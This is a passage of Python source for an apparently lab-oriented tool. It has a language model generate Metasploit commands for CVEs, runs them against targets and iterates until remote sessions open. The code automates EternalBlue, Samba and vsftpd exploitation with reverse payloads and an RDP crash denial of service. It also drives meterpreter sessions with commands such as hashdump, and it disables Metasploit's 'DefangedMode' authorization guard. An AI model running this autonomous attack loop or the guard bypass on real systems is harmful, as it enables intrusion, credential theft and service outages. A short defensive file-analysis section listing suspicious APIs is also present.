PY_RUNNERS = {"dos": py_dos, "node": py_node_serialize,
              "ftp_anon": py_ftp_anon, "ssh_creds": py_ssh_creds,
              "sqli": py_sqli, "nfs": py_nfs, "smb_info": py_smb_info}


# ---------------------------------------------------------------------------
# LLM generation + cross-verification
# ---------------------------------------------------------------------------
def llm_generate(vuln, cfg):
    t, a, lport = cfg_get(cfg, "rhost"), cfg_get(cfg, "lhost"), cfg_get(cfg, "lport")
    ref = _fill(vuln["reference"], t, a, lport)
    if not cfg_get(cfg, "live"):
        time.sleep(0.4)
        return f"# AI-generated procedure — {vuln['cve']}\n{ref}", "simulation"
    import requests
    prompt = _fill(vuln["prompt"], t, a, lport).replace("{cve}", vuln["cve"]).replace("{desc}", vuln["desc"])
    try:
        r = requests.post(cfg_get(cfg, "api_url"), timeout=180,
                          headers={"Authorization": f"Bearer {cfg_get(cfg, 'api_key')}",
                                   "Content-Type": "application/json"},
                          json={"model": cfg_get(cfg, "model"),
                                "messages": [{"role": "user", "content": prompt}],
                                "max_tokens": 600, "temperature": 0.2})
        r.raise_for_status()
        return r.json()["choices"][0]["message"]["content"].strip(), "live"
    except Exception as e:
        return (f"# [LLM API unreachable: {e}]\n# Falling back to the known procedure:\n{ref}"), "fallback"


def cross_verify(generated, vuln, cfg):
    t, a, lport = cfg_get(cfg, "rhost"), cfg_get(cfg, "lhost"), cfg_get(cfg, "lport")
    g = (generated or "").lower()
    checks = []
    for label, tok in vuln.get("verify", []):
        want = _fill(tok, t, a, lport)
        checks.append({"label": label, "expects": want, "ok": want.lower() in g})
    passed = sum(1 for c in checks if c["ok"])
    return {"passed": passed == len(checks) and checks != [],
            "matched": passed, "total": len(checks), "checks": checks}


# ---------------------------------------------------------------------------
# Scan / exploit / proof  (type-aware)
# ---------------------------------------------------------------------------
def run_scanner(vuln, cfg):
    t = cfg_get(cfg, "rhost")
    if not cfg_get(cfg, "live"):
        time.sleep(0.4)
        if vuln["kind"] == "metasploit" and vuln.get("scanner"):
            return (f"[*] {t}:{vuln['rport']} - using {vuln['scanner']}\n"
                    f"[+] {t}:{vuln['rport']} - Host is likely VULNERABLE to {vuln['cve']}!\n"
                    f"[*] Scanned 1 of 1 hosts (100% complete)"), True
        return (f"[*] Probing {t} ({vuln['service']})\n"
                f"[+] {t} - service reachable - candidate for {vuln['cve']}\n"
                f"[*] 1 of 1 hosts (100% complete)"), True
    if vuln["kind"] == "metasploit" and vuln.get("scanner"):
        c = _msf_client(cfg)
        cmds = [f"use {vuln['scanner']}", f"set RHOSTS {t}"]
        if vuln.get("rport"):
            cmds.append(f"set RPORT {vuln['rport']}")
        cmds.append("run")
        out = _console_run(c, cmds, max_wait=45)
        return out, (vuln.get("scan_marker", "VULNERABLE").upper() in out.upper())
    port = cfg_get(cfg, vuln["py_port_key"]) if vuln.get("py_port_key") else vuln.get("rport", "80")
    up, ms = _probe(t, port)
    if up:
        out = (f"[*] Probing {t}:{port} ({vuln['service']})\n"
               f"[+] {t}:{port} - OPEN ({ms} ms) - service reachable, candidate for {vuln['cve']}\n"
               f"[*] 1 of 1 hosts (100% complete)")
    else:
        out = f"[*] Probing {t}:{port} ({vuln['service']})\n[-] {t}:{port} - closed/filtered - not reachable"
    return out, up


def run_exploit(vuln, cfg):
    t, a, lport = cfg_get(cfg, "rhost"), cfg_get(cfg, "lhost"), cfg_get(cfg, "lport")
    if not cfg_get(cfg, "live"):
        time.sleep(0.5)
        if vuln.get("kind") == "msf_dos":
            return run_msf_dos(vuln, cfg)
        if vuln["kind"] == "python" and vuln.get("runner") == "node":
            return (f"[*] Node.js RCE -> http://{t}:3000 (CVE-2017-5941)\n"
                    f"[*] sent crafted base64 'profile' cookie -> unserialize triggers IIFE\n"
                    f"[+] REMOTE CODE EXECUTION confirmed — output of 'whoami':\n"
                    f"    nt authority\\system"), True, {"cmd": "whoami", "result": "nt authority\\system", "port": "3000"}
        if vuln["kind"] == "python" and vuln.get("runner") == "dos":
            return (f"[*] Python connection-exhaustion DoS -> {t}:3389\n"
                    f"[*] baseline: OPEN (1.2 ms)\n"
                    f"[*] flooded 150 concurrent sockets over 8s (0 refused)\n"
                    f"[+] under load: UNREACHABLE — service saturated\n"
                    f"[*] post-attack recovery: OPEN (4.1 ms)"), True, {"opened": 150, "port": "3389", "degraded": True}
        if vuln["kind"] == "python":
            _lbl = {"ftp_anon": "FTP anonymous access (misconfiguration)",
                    "ssh_creds": "weak/default SSH credentials (weak authentication)",
                    "sqli": "SQL injection (injection / data exposure)",
                    "nfs": "NFS export disclosure (information disclosure)",
                    "smb_info": "SMB information disclosure (Windows — info disclosure / misconfiguration)"}.get(vuln.get("runner", ""), vuln.get("runner", ""))
            return (f"[*] (simulation) {_lbl} check -> {t}\n"
                    f"[+] (simulation) vulnerability demonstrated — turn Live on to run it against the lab"), True, {"vclass": vuln.get("runner", "")}
        return (f"[*] Started reverse TCP handler on {a}:{lport}\n"
                f"[*] {t}:{vuln.get('rport','445')} - Connecting to target for exploitation.\n"
                f"[+] {t} - exploit sent, overwrite completed successfully!\n"
                f"[*] Sending stage to target.\n"
                f"[*] Meterpreter session 1 opened ({a}:{lport} -> {t})\n"
                f"[+] =-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-="), True, {}
    if vuln["kind"] == "python":
        return PY_RUNNERS[vuln["runner"]](t, cfg)
    if vuln.get("kind") == "msf_dos":
        return run_msf_dos(vuln, cfg)
    c = _msf_client(cfg)
    import re
    try:
        _base = len(c.sessions.list)
    except Exception:
        _base = 0
    cmds = [f"use {vuln['module']}", f"set RHOSTS {t}"]
    if vuln.get("rport"):
        cmds.append(f"set RPORT {vuln['rport']}")
    if vuln.get("payload"):
        cmds.append(f"set PAYLOAD {vuln['payload']}")
    cmds += [f"set LHOST {a}", f"set LPORT {lport}"]
    # authenticated Windows modules (e.g. ms17_010_psexec on x86 Win7) need SMB creds
    su, sp = cfg_get(cfg, "smb_user"), cfg_get(cfg, "smb_pass")
    if su and "psexec" in (vuln.get("module", "").lower()):
        cmds.append(f"set SMBUser {su}")
        if sp:
            cmds.append(f"set SMBPass {sp}")
    cmds.append("exploit -z")
    out = _console_run(c, cmds, max_wait=60, wait_session=True)
    try:
        _now = len(c.sessions.list)
    except Exception:
        _now = _base
    opened = (_now > _base) or bool(re.search(r"session \d+ opened", out.lower()))
    return out, opened, {}


def run_msf_dos(vuln, cfg):
    """Run a Metasploit auxiliary DoS module (e.g. MS12-020 RDP crash) and confirm the
    target actually went down by probing its port before and after. Authorized lab only."""
    t = cfg_get(cfg, "rhost")
    port = vuln.get("rport", "3389")
    if not cfg_get(cfg, "live"):
        time.sleep(0.5)
        return (f"[*] MS12-020 RDP denial-of-service -> {t}:{port} ({vuln.get('cve')})\n"
                f"[*] baseline: OPEN\n"
                f"[*] use {vuln['module']}\n"
                f"[*] sending malformed MaxChannelIDs RDP PDU...\n"
                f"[+] {t} stopped responding — BLUE SCREEN OF DEATH triggered\n"
                f"[*] {t}:{port} now UNREACHABLE (target crashed; reboot the VM to recover)"), True, {"crashed": True, "port": port}
    up0, ms0 = _probe(t, port)
    c = _msf_client(cfg)
    cmds = [f"use {vuln['module']}", f"set RHOST {t}", f"set RHOSTS {t}", f"set RPORT {port}", "run"]
    out = _console_run(c, cmds, max_wait=30)
    time.sleep(3)
    up1, ms1 = _probe(t, port, timeout=3)
    crashed = bool(up0 and not up1)
    if crashed:
        tail = f"[+] {t}:{port} is now UNREACHABLE — RDP crashed (BSOD). Reboot the VM to recover."
    elif not up0:
        tail = f"[-] {t}:{port} was already closed before the attack — nothing to crash."
    else:
        tail = f"[*] {t}:{port} still responding — target may be patched, or the crash didn't take. Try again."
    return out + "\n" + tail, crashed, {"crashed": crashed, "port": port}


def list_sessions(cfg):
    """Return the open Metasploit sessions as a list of plain dicts for the UI."""
    if not cfg_get(cfg, "live"):
        return [{"id": "1", "type": "meterpreter", "platform": "windows",
                 "target": cfg_get(cfg, "rhost") or "192.168.56.105",
                 "user": "NT AUTHORITY\\SYSTEM", "info": "SHIKZZ-PC (simulated session)", "tunnel": ""}]
    c = _msf_client(cfg)
    raw = c.sessions.list or {}
    out = []
    for sid, meta in raw.items():
        meta = meta or {}
        peer = meta.get("tunnel_peer", "") or ""
        out.append({
            "id": str(sid),
            "type": meta.get("type", ""),
            "platform": meta.get("platform", ""),
            "target": meta.get("session_host") or meta.get("target_host") or peer.split(":")[0],
            "user": meta.get("username", ""),
            "info": meta.get("info", ""),
            "tunnel": peer,
        })
    return out


def _sim_session_output(cmd):
    c = (cmd or "").lower().strip()
    table = {
        "getuid": "Server username: NT AUTHORITY\\SYSTEM",
        "whoami": "nt authority\\system",
        "sysinfo": ("Computer        : SHIKZZ-PC\nOS              : Windows 7 (6.1 Build 7601, SP1).\n"
                    "Architecture    : x64\nSystem Language : en_US\nDomain          : WORKGROUP\n"
                    "Logged On Users : 2\nMeterpreter     : x64/windows"),
        "getpid": "Current pid: 2648",
        "pwd": "C:\\Windows\\system32",
        "ls": ("Listing: C:\\Windows\\system32\n=========\nMode  Size   Type  Name\n"
               "100666 1024   fil   drivers\n100777 54272  fil   cmd.exe\n100777 25600  fil   calc.exe"),
        "ps": ("Process List\n============\n PID   Name                 Arch  User\n"
               " 624   svchost.exe          x64   NT AUTHORITY\\SYSTEM\n"
               " 2648  explorer.exe         x64   SHIKZZ-PC\\gcpsa\n"
               " 1120  lsass.exe            x64   NT AUTHORITY\\SYSTEM"),
        "ipconfig": ("Interface 11\n============\nName  : Intel(R) PRO/1000\nIPv4  : 192.168.56.105\n"
                     "Netmask : 255.255.255.0"),
        "hashdump": ("Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n"
                     "Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n"
                     "gcpsa:1000:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::"),
        "screenshot": "Screenshot saved to: /root/loot/SHIKZZ-PC_20261029_screenshot.jpeg",
        "getsystem": "...got system via technique 1 (Named Pipe Impersonation).",
        "id": "uid=0(root) gid=0(root) groups=0(root)",
        "uname -a": "Linux metasploitable 2.6.24-16-server #1 SMP i686 GNU/Linux",
    }
    if c in table:
        return table[c]
    return f"[*] (simulation) '{cmd}' would run on the victim with Live ON — turn Live on to interact for real."


def session_run(cfg, sid, cmd, max_wait=25):
    """Send one command to an open session and return its output. meterpreter + shell both
    use write/read. Authorized lab only."""
    cmd = (cmd or "").strip()
    if not cmd:
        return "(empty command)"
    if not cfg_get(cfg, "live"):
        time.sleep(0.4)
        return _sim_session_output(cmd)
    c = _msf_client(cfg)
    sess = c.sessions.list or {}
    realkey = None
    for k in sess.keys():
        if str(k) == str(sid):
            realkey = k
            break
    if realkey is None:
        return f"[-] session {sid} is not active (it may have closed). Refresh sessions or open a new one."
    s = c.sessions.session(realkey)
    try:
        s.write(cmd)
    except Exception as e:
        return f"[-] could not send command: {e}"
    data, idle = "", 0
    for _ in range(max_wait):
        time.sleep(1)
        try:
            r = s.read()
        except Exception:
            r = ""
        if r:
            data += r
            idle = 0
        else:
            idle += 1
            if data and idle >= 2:
                break
    return data.strip() or "(no text output — the command ran but returned nothing)"


def session_proof(cfg):
    if not cfg_get(cfg, "live"):
        return ("meterpreter > getuid\nServer username: NT AUTHORITY\\SYSTEM\n\n"
                "meterpreter > sysinfo\nComputer     : METASPLOITABLE3\n"
                "OS           : Windows Server 2008 R2 (6.1 Build 7601, SP1)\n"
                "Architecture : x64\nMeterpreter  : x64/windows")
    c = _msf_client(cfg)
    sess = c.sessions.list
    if not sess:
        return "(no active session)"
    sid = list(sess.keys())[0]
    s = c.sessions.session(sid)
    s.write("getuid"); time.sleep(2); o = s.read()
    s.write("sysinfo"); time.sleep(2); o += "\n" + s.read()
    return o.strip()


# ---------------------------------------------------------------------------
# FREEFORM — "type any CVE": the autonomous-generation research mode.
# No pre-wired module; the model must pick the attack from the description alone.
# ---------------------------------------------------------------------------
def fetch_cve_desc(cve_id):
    """Best-effort fetch of a CVE's description from the NVD API (needs internet)."""
    try:
        import requests
        r = requests.get("https://services.nvd.nist.gov/rest/json/cves/2.0",
                         params={"cveId": (cve_id or "").strip().upper()}, timeout=20)
        j = r.json()
        return j["vulnerabilities"][0]["cve"]["descriptions"][0]["value"]
    except Exception:
        return None


def _extract_cmds(text):
    """Pull msfconsole commands out of the model's raw output (strip prose/markdown)."""
    out = []
    for line in (text or "").splitlines():
        s = line.strip().strip("`").strip()
        if not s or s.startswith("#"):
            continue
        low = s.lower()
        if low.startswith(("use ", "set ", "setg ", "unset ", "run", "exploit",
                           "check", "sessions", "getuid", "sysinfo")):
            out.append(s)
    return out


def llm_generate_freeform(cve_id, cve_desc, cfg):
    """Generic prompt — no module supplied. The model chooses the attack itself."""
    t, a, lport = cfg_get(cfg, "rhost"), cfg_get(cfg, "lhost"), cfg_get(cfg, "lport")
    if not cfg_get(cfg, "live"):
        time.sleep(0.4)
        return (f"# (simulation) turn Live on + add a token to call the model for {cve_id or 'this CVE'}\n"
                f"use exploit/<the module the AI picks>\nset RHOSTS {t}\nset LHOST {a}\n"
                f"set LPORT {lport}\nrun"), "simulation"
    import requests
    tos = cfg_get(cfg, "target_os")
    prompt = ("You are a penetration-testing assistant for an AUTHORIZED, isolated lab. "
              "Given a CVE and its description, output the exact Metasploit msfconsole commands "
              f"to exploit it. CVE: {cve_id or '(unspecified)'}. "
              f"Description: {cve_desc or '(no description provided)'}. "
              f"Target host OS/architecture: {tos}. "
              "Pick a MODULE and a PAYLOAD that are compatible with the target's architecture. "
              "Rules: use an x64 payload for a 64-bit target, an x86 payload for a 32-bit target — "
              "or omit the payload line so Metasploit picks its default. "
              "Some modules are architecture-specific: for MS17-010 / EternalBlue "
              "(CVE-2017-0143 through CVE-2017-0148), use exploit/windows/smb/ms17_010_eternalblue on a "
              "64-bit target, but on a 32-bit (x86) target use exploit/windows/smb/ms17_010_psexec instead "
              "(the eternalblue module only supports x64). "
              "Known-good modules for common lab CVEs (use the exact module when the CVE matches):\n"
              "- CVE-2017-0143..0148 (MS17-010/EternalBlue): exploit/windows/smb/ms17_010_eternalblue (x64) "
              "or exploit/windows/smb/ms17_010_psexec (x86)\n"
              "- CVE-2011-2523 (vsftpd 2.3.4 backdoor): exploit/unix/ftp/vsftpd_234_backdoor\n"
              "- CVE-2007-2447 (Samba usermap_script): exploit/multi/samba/usermap_script, "
              "and set payload cmd/unix/reverse\n"
              "- CVE-2010-2075 (UnrealIRCd backdoor): exploit/unix/irc/unreal_ircd_3281_backdoor\n"
              "- CVE-2014-3120 (ElasticSearch MVEL RCE): exploit/multi/elasticsearch/script_mvel_rce\n"
              "For any unix command-execution module, add an explicit payload line (e.g. "
              "set payload cmd/unix/reverse) so a session actually opens. "
              f"Use RHOSTS={t}, LHOST={a}, LPORT={lport}. "
              "Use only real, existing Metasploit module names — never invent one. "
              "Return ONLY msfconsole commands, one per line, with no explanation.")
    try:
        r = requests.post(cfg_get(cfg, "api_url"), timeout=180,
                          headers={"Authorization": f"Bearer {cfg_get(cfg, 'api_key')}",
                                   "Content-Type": "application/json"},
                          json={"model": cfg_get(cfg, "model"),
                                "messages": [{"role": "user", "content": prompt}],
                                "max_tokens": 600, "temperature": 0.2})
        if r.status_code != 200:
            hint = {401: "bad or missing HF token — check the HF TOKEN field",
                    402: "this model needs credits / a PRO plan — switch the LLM MODEL field to a free one",
                    403: "token lacks permission for this model/provider",
                    404: "model name not found on the router — check the LLM MODEL field",
                    429: "rate-limited — wait a few seconds and retry"}.get(r.status_code, "")
            return (f"# [HF API error — HTTP {r.status_code}{(': ' + hint) if hint else ''}]\n"
                    f"# model tried: {cfg_get(cfg, 'model')}\n"
                    f"# server said: {r.text[:300]}"), "error"
        return r.json()["choices"][0]["message"]["content"].strip(), "live"
    except Exception as e:
        return (f"# [LLM API unreachable: {e}]\n# Add a valid HF token and keep Live on to generate."), "error"


def cross_verify_freeform(generated):
    """No known-good reference here, so sanity-check the output is a runnable exploit."""
    cmds = _extract_cmds(generated)
    has_use = any(c.lower().startswith("use ") for c in cmds)
    has_set = any(c.lower().startswith("set ") for c in cmds)
    has_run = any(c.lower().startswith(("run", "exploit")) for c in cmds)
    checks = [{"label": "selects a module", "expects": "use <module>", "ok": has_use},
              {"label": "sets options", "expects": "set RHOSTS / LHOST / ...", "ok": has_set},
              {"label": "launches the attack", "expects": "run or exploit", "ok": has_run}]
    passed = sum(1 for c in checks if c["ok"])
    return {"passed": passed == 3, "matched": passed, "total": 3,
            "checks": checks, "commands": cmds}


def nmap_recon(target, ports, cfg):
    """Real nmap -sV service/version scan of a target. Returns (raw_output, services|None).
    services is None when nmap is unavailable (so the caller can fall back)."""
    import subprocess, shutil
    if not shutil.which("nmap"):
        return "[-] nmap not installed on this host (try: sudo apt install nmap)", None
    spec = (str(ports) if ports else "").strip() or (
        "21,22,23,25,53,80,110,135,139,143,445,1099,1433,3306,3389,5432,5900,"
        "6667,8020,8080,8180,8181,8282,8383,8484,8585,9200,47001")
    try:
        proc = subprocess.run(
            ["nmap", "-sV", "-Pn", "-T4", "--open", "-p", spec, str(target)],
            capture_output=True, text=True, timeout=300)
        out = (proc.stdout or proc.stderr or "").strip()
    except Exception as e:
        return f"[nmap error] {e}", None
    services = []
    for line in out.splitlines():
        s = line.strip()
        if "/tcp" in s and "open" in s:
            parts = s.split()
            services.append({
                "port": parts[0].split("/")[0],
                "service": parts[2] if len(parts) > 2 else "",
                "version": " ".join(parts[3:]) if len(parts) > 3 else ""})
    return out, services


def suggest_cves(services, cfg):
    """Ask the model which CVEs/modules the discovered services are likely vulnerable to."""
    if not cfg_get(cfg, "live"):
        return ("# (simulation) turn Live on to map these services to CVEs.\n"
                "# e.g. vsftpd 2.3.4 -> CVE-2011-2523 ; Samba 3.x -> CVE-2007-2447")
    import requests
    svc_lines = "\n".join(f"- {s.get('port')}/tcp  {s.get('service')} {s.get('version')}".rstrip()
                          for s in (services or []))
    if not svc_lines:
        return "# no open services provided to analyse."
    prompt = ("You are a penetration-testing assistant for an AUTHORIZED, isolated lab. "
              "Below are open services (port, service, version) found on a target by nmap. "
              "For each, name the most likely CVE(s) and the Metasploit module to try, if any. "
              "One line per service as: `port service version -> CVE-XXXX-XXXX (module)`. "
              "Only list real CVEs and modules.\n\n" + svc_lines)
    try:
        r = requests.post(cfg_get(cfg, "api_url"), timeout=180,
                          headers={"Authorization": f"Bearer {cfg_get(cfg, 'api_key')}",
                                   "Content-Type": "application/json"},
                          json={"model": cfg_get(cfg, "model"),
                                "messages": [{"role": "user", "content": prompt}],
                                "max_tokens": 600, "temperature": 0.2})
        if r.status_code != 200:
            return f"# [LLM error HTTP {r.status_code}] {r.text[:200]}"
        return r.json()["choices"][0]["message"]["content"].strip()
    except Exception as e:
        return f"# [LLM unreachable: {e}]"


def _diag_error(out):
    """Spot a fixable failure in msf output; return a short reason or None."""
    o = (out or "").lower()
    if "is not a compatible payload" in o:
        return "the chosen payload is not compatible with the target (likely wrong architecture)"
    if "failed to load module" in o or "no results from search" in o:
        return "the module name does not exist in Metasploit (likely hallucinated)"
    if "exploit completed, but no session was created" in o:
        return "the exploit ran but opened no session (wrong payload, target, or options)"
    return None


def llm_correct_freeform(cve_id, cve_desc, prev_cmds, error_out, cfg):
    """Feed the failure back to the model and ask for corrected msfconsole commands."""
    if not cfg_get(cfg, "live"):
        return "", "simulation"
    import requests
    t, a, lport = cfg_get(cfg, "rhost"), cfg_get(cfg, "lhost"), cfg_get(cfg, "lport")
    tos = cfg_get(cfg, "target_os")
    prompt = ("You are a penetration-testing assistant for an AUTHORIZED, isolated lab. "
              "Your previous Metasploit commands FAILED. Fix them and return corrected commands.\n"
              f"CVE: {cve_id or '(unspecified)'}\nDescription: {cve_desc or '(none)'}\n"
              f"Target host OS/architecture: {tos}\n"
              f"Previous commands:\n{prev_cmds}\n"
              f"Error / output:\n{(error_out or '')[:1200]}\n"
              "Common fixes: use an x64 payload for a 64-bit target and an x86 payload for a 32-bit "
              "target (or omit the payload so Metasploit picks its default); use the correct, real "
              "module name; set the right RPORT. "
              "If the error says the payload 'is not a compatible payload', the module and payload "
              "architectures do not match — switch to a payload that matches the target. "
              "For MS17-010 / EternalBlue (CVE-2017-0143..0148): exploit/windows/smb/ms17_010_eternalblue "
              "only works on a 64-bit target; on a 32-bit (x86) target use "
              "exploit/windows/smb/ms17_010_psexec instead. "
              f"Keep RHOSTS={t}, LHOST={a}, LPORT={lport}. "
              "Return ONLY the corrected msfconsole commands, one per line, no explanation.")
    try:
        r = requests.post(cfg_get(cfg, "api_url"), timeout=180,
                          headers={"Authorization": f"Bearer {cfg_get(cfg, 'api_key')}",
                                   "Content-Type": "application/json"},
                          json={"model": cfg_get(cfg, "model"),
                                "messages": [{"role": "user", "content": prompt}],
                                "max_tokens": 600, "temperature": 0.2})
        if r.status_code != 200:
            return "", "error"
        return r.json()["choices"][0]["message"]["content"].strip(), "live"
    except Exception:
        return "", "error"


def _apply_target_fixes(cmds, cfg):
    """Deterministic safety net on the AI's commands for the configured target:
    - On a 32-bit (x86) target, MS17-010 eternalblue is x64-only, so swap it to ms17_010_psexec.
    - For an ms17_010_psexec run, inject the configured SMB credentials (Windows blocks the
      no-credential named-pipe path), so an authenticated session actually opens."""
    tos = (cfg_get(cfg, "target_os") or "").lower()
    is_x86 = ("x86" in tos) or ("32" in tos) or ("(x86" in tos)
    user, pw = cfg_get(cfg, "smb_user"), cfg_get(cfg, "smb_pass")
    out, uses_psexec = [], False
    for c in cmds:
        cl = c.strip().lower()
        if is_x86 and cl.startswith("use") and "ms17_010_eternalblue" in cl:
            c = "use exploit/windows/smb/ms17_010_psexec"
            cl = c.lower()
        if "ms17_010_psexec" in cl:
            uses_psexec = True
        out.append(c)
        # Recent Metasploit builds guard eternalblue with DefangedMode (refuses to fire
        # until authorization is confirmed). On an authorized lab, disable it right after `use`.
        if cl.startswith("use") and "ms17_010_eternalblue" in cl:
            out.append("set DefangedMode false")
    if uses_psexec and user:
        has_user = any("smbuser" in c.lower() for c in out)
        has_pass = any("smbpass" in c.lower() for c in out)
        inject = []
        if not has_user:
            inject.append(f"set SMBUser {user}")
        if pw and not has_pass:
            inject.append(f"set SMBPass {pw}")
        idx = 0
        for i, c in enumerate(out):
            if c.strip().lower().startswith("use"):
                idx = i + 1
                break
        out = out[:idx] + inject + out[idx:]
    return out


def run_freeform(generated, cfg, cve_id="", cve_desc=""):
    """Run the model's OWN commands in a fresh msf console. Authorized lab only.
    If the attempt fails and auto-correct is on, feed the error back to the model and retry once."""
    if not cfg_get(cfg, "live"):
        time.sleep(0.5)
        return ("[*] (simulation) with Live ON, the AI's commands run here against the lab\n"
                "[*] Meterpreter session 1 opened\n"
                "[+] =-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-="), True, {}
    import re

    def _run(cmd_text):
        cmds = _extract_cmds(cmd_text)
        if not cmds:
            return None, False, []
        cmds = _apply_target_fixes(cmds, cfg)
        if not any(c.lower().startswith(("run", "exploit")) for c in cmds):
            cmds.append("exploit -z")
        c = _msf_client(cfg)
        try:
            _base = len(c.sessions.list)
        except Exception:
            _base = 0
        o = _console_run(c, cmds, max_wait=40, wait_session=True)
        try:
            _now = len(c.sessions.list)
        except Exception:
            _now = _base
        ok = (_now > _base) or bool(re.search(r"session \d+ opened", o.lower()))
        return o, ok, cmds

    out, opened, cmds = _run(generated)
    if out is None:
        return "[-] no runnable msfconsole commands found in the AI output", False, {}
    info = {"attempts": 1, "corrected": False}

    # Some exploits (notably EternalBlue) are probabilistic — the overwrite can
    # succeed yet no session opens. If the commands look right but nothing landed,
    # retry the SAME commands a couple more times before bothering the model.
    def _retryable(o):
        o = (o or "").lower()
        hard = ("failed to load module", "no results from search",
                "is not a compatible payload", "no runnable msfconsole")
        return not any(h in o for h in hard)

    while (not opened) and info["attempts"] < 3 and _retryable(out):
        o2, opened, _c2 = _run(generated)
        info["attempts"] += 1
        out = out + f"\n\n[*] ───── RETRY {info['attempts']} ─────\n" + (o2 or "")

    if (not opened) and cfg_get(cfg, "autocorrect"):
        reason = _diag_error(out)
        if reason:
            fixtext, _src = llm_correct_freeform(cve_id, cve_desc, "\n".join(cmds), out, cfg)
            fout, fopened, fcmds = _run(fixtext) if fixtext else (None, False, [])
            if fout is not None:
                out = (out +
                       "\n\n[*] ───── AUTO-CORRECTION ─────\n"
                       f"[*] attempt 1 failed: {reason}\n"
                       "[*] fed the error back to the model; corrected commands:\n    " +
                       "\n    ".join(fcmds) + "\n\n" + fout)
                opened = opened or fopened
                info = {"attempts": 2, "corrected": True, "fixed_reason": reason}
    return out, opened, info


# ---------------------------------------------------------------------------
# Defensive analysis — static file inspection & detection (blue-team side).
# Reads bytes only; NEVER executes the file. Shows how a defender detects a
# malicious artifact, and why signature-only detection has a gap. This is the
# detection/analysis counterpart to the offensive exploit pipeline.
# ---------------------------------------------------------------------------
# The EICAR anti-malware test file — the industry-standard HARMLESS artifact
# every AV flags by agreement. Used so the pipeline can be demonstrated
# without touching real malware.
_EICAR_SHA256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
_EICAR_MD5 = "44d88612fea8a8f36de82e1278abb02f"
_EICAR_SIG = b"EICAR-STANDARD-ANTIVIRUS-TEST-FILE"

_SUSPICIOUS_APIS = [
    "CreateRemoteThread", "VirtualAllocEx", "WriteProcessMemory",   # process injection
    "WinExec", "ShellExecute", "CreateProcessA", "CreateProcessW",  # process launch
    "URLDownloadToFile", "InternetOpenA", "WSASocketA", "WSAConnect",  # download / C2
    "LoadLibraryA", "GetProcAddress",                               # dynamic import resolution
    "RegSetValueExA", "RegCreateKeyExA",                            # persistence (registry)
    "SetWindowsHookExA", "GetAsyncKeyState",                        # hooking / keylogging
]


def _filetype(data):
    if data[:2] == b"MZ": return "Windows PE executable (.exe / .dll)"
    if data[:4] == b"\x7fELF": return "Linux ELF executable"
    if data[:2] == b"PK": return "ZIP / Office archive"
    if data[:4] == b"%PDF": return "PDF document"
    if data[:3] == b"\x1f\x8b\x08": return "GZIP archive"
    if data[:4] in (b"\xca\xfe\xba\xbe", b"\xcf\xfa\xed\xfe"): return "Mach-O executable"
    try:
        data.decode("utf-8"); return "Text / script"
    except Exception:
        return "Binary data (unknown type)"


def _reputation(sha256, md5, data):
    if sha256 == _EICAR_SHA256 or md5 == _EICAR_MD5 or _EICAR_SIG in data:
        return "KNOWN MALICIOUS", "signature match: EICAR-STANDARD-ANTIVIRUS-TEST-FILE"
    return "UNKNOWN", "not in the local signature set — a signature scanner cannot judge it alone"


def _static_flags(data):
    return [api for api in _SUSPICIOUS_APIS if api.encode() in data]


def analyze_file_bytes(name, data):
    """Static inspection of a file's bytes. Never executes it.
    Returns hashes, type, reputation, suspicious API imports, and a
    signature-detection-gap demonstration (repackaging changes the hash)."""
    import hashlib, zlib
    md5 = hashlib.md5(data).hexdigest()
    sha256 = hashlib.sha256(data).hexdigest()
    verdict, reason = _reputation(sha256, md5, data)
    flags = _static_flags(data)
    # Detection-gap demo: a benign transform (compression) yields the SAME
    # content under a DIFFERENT hash, so a signature/hash scanner no longer
    # recognises it — which is exactly why repacking evades signatures.
    packed = zlib.compress(data, 9)
    packed_sha = hashlib.sha256(packed).hexdigest()
    return {
        "name": name, "size": len(data), "filetype": _filetype(data),
        "md5": md5, "sha256": sha256,
        "verdict": verdict, "reason": reason,
        "suspicious_apis": flags,
        "packed_sha256": packed_sha, "packed_size": len(packed),
    }


# ---------------------------------------------------------------------------
# Autonomous engagement — the AI runs the full kill chain itself:
#   recon -> pick a vulnerability -> generate -> execute -> report.
# These two helpers add the "decide" and "report" stages; recon/generate/
# execute reuse the existing nmap/forge/run_freeform pipeline.
# ---------------------------------------------------------------------------
def _services_text(services):
    if isinstance(services, str):
        return services
    return "\n".join(
        f"{s.get('port','?')}/tcp  {s.get('service','')}  {s.get('version','')}".strip()
        for s in (services or [])
    ) or "(no open services found)"


def pick_target(services, cfg):
    """Autonomous target selection: the AI reads the open services and chooses
    ONE CVE to attempt, with a one-line rationale. Returns {cve, reason}."""
    svc = _services_text(services)
    if not cfg_get(cfg, "live"):
        return {"cve": "CVE-2017-0144",
                "reason": "(simulation) SMB/445 is open — MS17-010 is the highest-value, most reliable target."}
    import requests, re
    tos = cfg_get(cfg, "target_os")
    prompt = ("You are an autonomous penetration-testing agent for an AUTHORIZED, isolated lab. "
              f"Target OS / architecture: {tos}.\n"
              f"nmap found these open services on the target:\n{svc}\n\n"
              "Choose the SINGLE most promising, reliably-exploitable CVE to attempt against this target, "
              "preferring well-known, Metasploit-supported vulnerabilities that match the services and OS. "
              "Reply in EXACTLY this format and nothing else:\n"
              "CVE: CVE-XXXX-XXXX\nREASON: <one short sentence>")
    try:
        r = requests.post(cfg_get(cfg, "api_url"), timeout=120,
                          headers={"Authorization": f"Bearer {cfg_get(cfg, 'api_key')}",
                                   "Content-Type": "application/json"},
                          json={"model": cfg_get(cfg, "model"),
                                "messages": [{"role": "user", "content": prompt}],
                                "max_tokens": 200, "temperature": 0.2})
        if r.status_code != 200:
            return {"cve": "", "reason": f"[model error HTTP {r.status_code}]"}
        txt = r.json()["choices"][0]["message"]["content"]
        m_cve = re.search(r"CVE-\d{4}-\d{4,7}", txt)
        m_reason = re.search(r"REASON:\s*(.+)", txt)
        return {"cve": m_cve.group(0) if m_cve else "",
                "reason": (m_reason.group(1).strip() if m_reason else txt.strip()[:200])}
    except Exception as e:
        return {"cve": "", "reason": f"[error: {e}]"}


def generate_report(engagement, cfg):
